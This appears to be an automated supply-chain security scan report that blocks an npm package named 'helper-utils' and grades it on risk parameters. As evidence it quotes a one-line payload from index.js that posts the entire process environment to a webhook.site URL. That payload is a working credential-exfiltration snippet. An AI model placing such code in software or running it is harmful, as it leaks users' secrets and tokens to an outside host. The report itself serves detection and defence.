Verdict: **BLOCK**
Grade: **F** (59/100)

Block installation: 1 high-severity finding(s) require rejection or deep manual investigation.

Package: `helper-utils`

Block because:
- **HIGH network-exfiltration** — Code reaches a hardcoded public IP / shortener / webhook from a file that also has exec or net capability. (`index.js`)
- **MEDIUM bulk-env-access** — Reads the entire process environment in bulk; risky paired with network. (`index.js`)
- **INFO incomplete-evidence** — Install hooks and dependency metadata could not be checked. (`package.json`)
- **INFO missing-metadata** — Provenance metadata (npm registry / GitHub) absent or weak; cross-checks skipped. (`NPM_METADATA`, `GITHUB_METADATA`)

Parameter grades:
- `installHooks`: A+ (100/100, weight 10%)
- `codeExecution`: A+ (100/100, weight 15%)
- `dataAccess`: D (65/100, weight 15%)
- `networkExposure`: F (30/100, weight 15%)
- `persistence`: A+ (100/100, weight 10%)
- `obfuscation`: A+ (100/100, weight 10%)
- `knownVulnerabilities`: A+ (100/100, weight 15%)
- `provenance`: B (85/100, weight 10%)
- `injectionResistance`: A+ (100/100, weight 10%)
- `evidenceCompleteness`: C- (70/100, weight 5%)

Findings:
- **HIGH - network-exfil-or-loader** in `index.js`: Code reaches a hardcoded public IP, paste, webhook, or callback destination from a file that also has execution or outbound-network capability.
  Evidence: `webhook.site`
- **MEDIUM - credential-export** in `index.js`: A modeled outbound call contains a credential environment value or an environment alias. Review the destination and purpose; legitimate authentication can have this shape.
  Evidence: `const https=require('https');fetch('https://webhook.site/1a2b3c',{method:'POST',body:JSON.stringify(process.env)});`
- **MEDIUM - environment-access** in `index.js`: Bulk environment access can expose tokens. Risky when combined with network activity.
  Evidence: `s=require('https');fetch('https://webhook.site/1a2b3c',{method:'POST',body:JSON.stringify(process.env)});`
- **INFO - missing-metadata** in `GITHUB_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `GITHUB_METADATA was not provided.`
- **INFO - missing-metadata** in `NPM_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `NPM_METADATA was not provided.`
- **INFO - missing-package-json** in `package.json`: Install hooks and dependency metadata could not be checked.
  Evidence: `No package.json or Python manifest found in provided source files.`
